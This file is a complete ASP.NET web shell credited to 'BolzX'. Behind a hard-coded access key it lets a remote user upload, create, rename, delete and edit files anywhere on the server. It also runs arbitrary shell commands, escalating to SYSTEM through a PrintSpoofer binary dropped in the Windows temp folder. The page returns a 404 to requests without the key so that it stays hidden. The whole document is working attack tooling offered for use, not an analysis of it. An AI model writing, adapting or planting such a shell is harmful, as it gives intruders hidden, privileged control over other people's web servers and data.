<%@ Page Language="C#" Debug="true" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Collections.Generic" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Web" %>

<script runat="server">
    // 1. Configuration
    string url_key = "LojinBang"; 
    string cwd = "";
    string msg = "";
    string output = "";
    string editFile = "";
    string content = "";
    List<string> files = new List<string>();

    void Page_Load(object sender, EventArgs e) {
        // Cek URL Key
        string req_key = Request["k"];
        if (req_key != url_key) {
            Response.StatusCode = 404;
            Response.End();
            return;
        }

        // Set CWD
        cwd = Request["d"] ?? Request["cwd"] ?? Server.MapPath(".");
        cwd = cwd.Replace("/", "\\");
        if (cwd.EndsWith("\\") && cwd.Length > 3) cwd = cwd.Substring(0, cwd.Length - 1);
        
        try { if (!Directory.Exists(cwd)) cwd = Server.MapPath("."); } catch { cwd = Server.MapPath("."); }

        // Action: Upload File
        if (Request.Files.Count > 0 && Request.Files[0].FileName != "") {
            try {
                string target = Path.Combine(cwd, Path.GetFileName(Request.Files[0].FileName));
                Request.Files[0].SaveAs(target);
                msg = "Uploaded: " + Path.GetFileName(target);
            } catch (Exception ex) { msg = "Upload failed: " + ex.Message; }
        }

        // Action: Create File
        string create_file = Request["create_file"];
        if (!string.IsNullOrEmpty(create_file)) {
            try {
                File.WriteAllText(Path.Combine(cwd, create_file), "");
                msg = "File created: " + create_file;
            } catch (Exception ex) { msg = "Create failed: " + ex.Message; }
        }

        // Action: Create Dir
        string create_dir = Request["create_dir"];
        if (!string.IsNullOrEmpty(create_dir)) {
            try {
                Directory.CreateDirectory(Path.Combine(cwd, create_dir));
                msg = "Dir created: " + create_dir;
            } catch (Exception ex) { msg = "Mkdir failed: " + ex.Message; }
        }

        // Action: Rename
        string r_old = Request["rename_old"];
        string r_new = Request["rename_new"];
        if (!string.IsNullOrEmpty(r_old) && !string.IsNullOrEmpty(r_new)) {
            try {
                string old_path = Path.Combine(cwd, r_old);
                string new_path = Path.Combine(cwd, r_new);
                if (Directory.Exists(old_path)) Directory.Move(old_path, new_path);
                else File.Move(old_path, new_path);
                msg = "Renamed: " + r_old + " -> " + r_new;
            } catch (Exception ex) { msg = "Rename failed: " + ex.Message; }
        }

        // Action: Delete
        string delFile = Request["del"];
        if (!string.IsNullOrEmpty(delFile)) {
            try {
                string delPath = Path.Combine(cwd, delFile);
                if (File.Exists(delPath)) File.Delete(delPath);
                else if (Directory.Exists(delPath)) Directory.Delete(delPath, true);
                msg = "Deleted: " + delFile;
            } catch (Exception ex) { msg = "Delete failed: " + ex.Message; }
        }

        // Action: Edit (Load)
        string edit = Request["edit"];
        if (!string.IsNullOrEmpty(edit)) {
            try {
                editFile = Path.Combine(cwd, edit);
                if (File.Exists(editFile)) content = File.ReadAllText(editFile);
            } catch { }
        }

        // Action: Edit (Save)
        if (!string.IsNullOrEmpty(Request["save_edit"]) && !string.IsNullOrEmpty(Request["edit_path"])) {
            try {
                File.WriteAllText(Request["edit_path"], Request["content"]);
                msg = "Saved: " + Path.GetFileName(Request["edit_path"]);
                cwd = Path.GetDirectoryName(Request["edit_path"]);
            } catch (Exception ex) { msg = "Save failed: " + ex.Message; }
        }

        // Action: Command Execution (SYSTEM via PrintSpoofer)
        string cmd = Request["cmd"];
        if (!string.IsNullOrEmpty(cmd)) {
            output = RunSystemCmd(cmd);
        }

        // File List
        try {
            string[] dirs = Directory.GetFileSystemEntries(cwd);
            foreach (string d in dirs) files.Add(Path.GetFileName(d));
        } catch { }
    }

    // Fungsi eksekusi command sebagai SYSTEM (menggunakan ps.exe)
    string RunSystemCmd(string cmd) {
        try {
            string tempOut = Path.GetTempFileName();
            // PrintSpoofer path
            string psExe = @"C:\Windows\Temp\ps.exe"; 
            string fullCmd = "";

            if (File.Exists(psExe)) {
                // Jika PrintSpoofer ada, jalan sebagai SYSTEM
                fullCmd = string.Format("\"{0}\" -c \"cmd /c {1} > {2}\"", psExe, cmd, tempOut);
            } else {
                // Fallback jika PrintSpoofer tidak ada
                fullCmd = string.Format("/c {0} > {1}", cmd, tempOut);
            }

            ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", fullCmd);
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            Process p = Process.Start(psi);
            p.WaitForExit();

            string result = File.Exists(tempOut) ? File.ReadAllText(tempOut) : "[-] Failed to run.";
            File.Delete(tempOut);
            return result;
        } catch (Exception ex) { return "[-] Error: " + ex.Message; }
    }
</script>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>.</title>
    <style>
        body { background: #0d1117; color: #c9d1d9; font-family: monospace; padding: 20px; }
        pre { background: #161b22; padding: 10px; border-radius: 5px; overflow-x: auto; color: #7ee787; }
        input, button, textarea { background: #21262d; color: #fff; border: 1px solid #30363d; padding: 5px; font-family: monospace; }
        a { color: #58a6ff; text-decoration: none; }
        a:hover { text-decoration: underline; }
        .box { border: 1px solid #30363d; padding: 15px; margin-bottom: 15px; border-radius: 5px; }
        table { width: 100%; border-collapse: collapse; text-align: left; }
        th, td { padding: 8px; border-bottom: 1px solid #30363d; }
        .msg { color: #f0883e; margin-bottom: 10px; }
        .footer { text-align: center; margin-top: 30px; color: #8b949e; font-size: 12px; border-top: 1px solid #30363d; padding-top: 10px; }
    </style>
</head>
<body>
    <h3># <%= Server.HtmlEncode(cwd) %></h3>
    <% if (!string.IsNullOrEmpty(msg)) { %><div class="msg"><%= Server.HtmlEncode(msg) %></div><% } %>

    <!-- Form CD + Navigasi -->
    <div class="box">
        <form method="POST">
            <input type="hidden" name="k" value="<%= url_key %>">
            <input type="text" name="cwd" value="<%= Server.HtmlEncode(cwd) %>" style="width: 60%;" autocomplete="off">
            <button type="submit">Go</button>
        </form>
        <div style="margin-top: 5px;">
            <a href="?k=<%= url_key %>&d=<%= Server.UrlEncode(Path.GetDirectoryName(cwd)) %>">[ .. ]</a>
            &nbsp;|&nbsp;
            <a href="?k=<%= url_key %>&d=<%= Server.UrlEncode(Server.MapPath(".")) %>">[ Home ]</a>
        </div>
    </div>

    <!-- Upload + Create + Rename -->
    <div class="box">
        <form method="POST" enctype="multipart/form-data" style="display:inline-block; margin-right: 20px;">
            <input type="hidden" name="k" value="<%= url_key %>">
            <input type="file" name="f">
            <button type="submit">Upload</button>
        </form>
        <form method="POST" style="display:inline-block; margin-right: 20px;">
            <input type="hidden" name="k" value="<%= url_key %>">
            <input type="text" name="create_file" placeholder="file.aspx" style="width: 120px;">
            <button type="submit">Create File</button>
        </form>
        <form method="POST" style="display:inline-block; margin-right: 20px;">
            <input type="hidden" name="k" value="<%= url_key %>">
            <input type="text" name="create_dir" placeholder="folder" style="width: 120px;">
            <button type="submit">Create Dir</button>
        </form>
        <br><br>
        <form method="POST" style="display:inline-block; margin-right: 20px;">
            <input type="hidden" name="k" value="<%= url_key %>">
            <input type="text" name="rename_old" placeholder="file_lama" style="width: 120px;">
            <input type="text" name="rename_new" placeholder="file_baru" style="width: 120px;">
            <button type="submit">Rename</button>
        </form>
    </div>

    <!-- CMD -->
    <div class="box">
        <form method="POST">
            <input type="hidden" name="k" value="<%= url_key %>">
            <input type="text" name="cmd" placeholder="command" style="width: 70%;" autocomplete="off" autofocus>
            <button type="submit">Run</button>
        </form>
        <% if (!string.IsNullOrEmpty(output)) { %>
            <pre><%= Server.HtmlEncode(output) %></pre>
        <% } %>
    </div>

    <!-- File Manager -->
    <div class="box">
        <h4>File Manager</h4>
        <table>
            <tr><th>Name</th><th>Size</th><th>Action</th></tr>
            <% foreach (string file in files) { 
                string path = Path.Combine(cwd, file);
                bool isDir = Directory.Exists(path);
                long size = 0;
                try { size = isDir ? 0 : new FileInfo(path).Length; } catch {}
            %>
                <tr>
                    <td>
                        <% if (isDir) { %>
                            [DIR] <a href="?k=<%= url_key %>&d=<%= Server.UrlEncode(path) %>"><%= Server.HtmlEncode(file) %></a>
                        <% } else { %>
                            [FILE] <%= Server.HtmlEncode(file) %>
                        <% } %>
                    </td>
                    <td><%= isDir ? "-" : size + " b" %></td>
                    <td>
                        <% if (!isDir) { %>
                            <a href="?k=<%= url_key %>&d=<%= Server.UrlEncode(cwd) %>&edit=<%= Server.UrlEncode(file) %>">edit</a> |
                            <a href="?k=<%= url_key %>&d=<%= Server.UrlEncode(cwd) %>&del=<%= Server.UrlEncode(file) %>" onclick="return confirm('Delete?')">del</a>
                        <% } %>
                    </td>
                </tr>
            <% } %>
        </table>
    </div>

    <!-- Edit File Modal -->
    <% if (!string.IsNullOrEmpty(editFile)) { %>
    <div class="box">
        <h4>Editing: <%= Server.HtmlEncode(Path.GetFileName(editFile)) %></h4>
        <form method="POST">
            <input type="hidden" name="k" value="<%= url_key %>">
            <input type="hidden" name="edit_path" value="<%= Server.HtmlEncode(editFile) %>">
            <textarea name="content" rows="15" style="width: 100%;"><%= Server.HtmlEncode(content) %></textarea>
            <button type="submit" name="save_edit" value="1">Save</button>
            <a href="?k=<%= url_key %>&d=<%= Server.UrlEncode(cwd) %>" style="display:inline-block; margin-top: 5px;">Cancel</a>
        </form>
    </div>
    <% } %>

    <div class="footer">
        Coded by BolzX
    </div>
</body>
</html>
